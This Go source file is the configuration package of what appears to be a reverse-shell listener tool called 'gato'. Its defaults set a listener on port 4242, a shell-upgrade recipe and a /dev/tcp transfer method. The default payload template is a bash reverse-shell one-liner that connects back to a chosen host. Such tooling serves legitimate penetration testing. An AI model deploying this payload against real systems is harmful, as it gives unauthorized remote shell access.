package config

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"

	"github.com/0xMoonrise/gato/internal/logging"
	"github.com/BurntSushi/toml"
)

const (
	ConfigFilename = "config.toml"
	Version        = "0.0.2"
)

type Config struct {
	Listener  ListenerConfig  `toml:"listener"`
	Interface InterfaceConfig `toml:"interface"`
	Shell     ShellConfig     `toml:"shell"`
	Transfer  TransferConfig  `toml:"transfer"`
	Payloads  PayloadConfig   `toml:"payloads"`
	Log       *logging.Logger `toml:"-"`
}

type ListenerConfig struct {
	Host string `toml:"host"`
	Port string `toml:"port"`
}

type InterfaceConfig struct {
	Name string `toml:"name"`
	IP   string `toml:"-"`
}

type ShellConfig struct {
	Recipe []string `toml:"recipe"`
}

type TransferConfig struct {
	TimeoutSeconds int    `toml:"timeout"`
	ListenPort     string `toml:"port_start"`
	Method         string `toml:"method"`
}

type PayloadConfig struct {
	Selected  int      `toml:"selected"`
	Templates []string `toml:"templates"`
}

func DefaultConfig() *Config {
	return &Config{
		Listener: ListenerConfig{
			Host: "0.0.0.0",
			Port: "4242",
		},
		Interface: InterfaceConfig{
			Name: "eth0",
		},
		Shell: ShellConfig{
			Recipe: []string{"script -qc /bin/bash /dev/null"},
		},
		Transfer: TransferConfig{
			TimeoutSeconds: 30,
			ListenPort:     "0",
			Method:         "devtcp",
		},
		Payloads: PayloadConfig{
			Selected:  0,
			Templates: []string{"bash -i >& /dev/tcp/%s/%s 0>&1"},
		},
		Log: logging.NewLogger(logging.LevelInfo),
	}
}

func Load(explicitPath string) (*Config, error) {
	cfg := DefaultConfig()

	path := explicitPath
	if path == "" {
		path = findConfigFile()
	}

	if path == "" {
		cfg.Log.Warning("No config file was loaded, using default config")
		return cfg, nil
	}

	if _, err := toml.DecodeFile(path, cfg); err != nil {
		if errors.Is(err, os.ErrNotExist) && explicitPath == "" {
			cfg.Log.Warning("No config file was loaded, using default config")
			return cfg, nil
		}
		return cfg, fmt.Errorf("loading config %q: %w", path, err)
	}

	return cfg, nil
}

func findConfigFile() string {
	locations := []string{ConfigFilename}

	if configHome := os.Getenv("XDG_CONFIG_HOME"); configHome != "" {
		locations = append(locations, filepath.Join(configHome, "gato", ConfigFilename))
	}

	if home, err := os.UserHomeDir(); err == nil {
		locations = append(locations, filepath.Join(home, ".config", "gato", ConfigFilename))
	}

	locations = append(locations, filepath.Join("/etc", "gato", ConfigFilename))

	for _, location := range locations {
		if _, err := os.Stat(location); err == nil {
			return location
		}
	}

	return ""
}
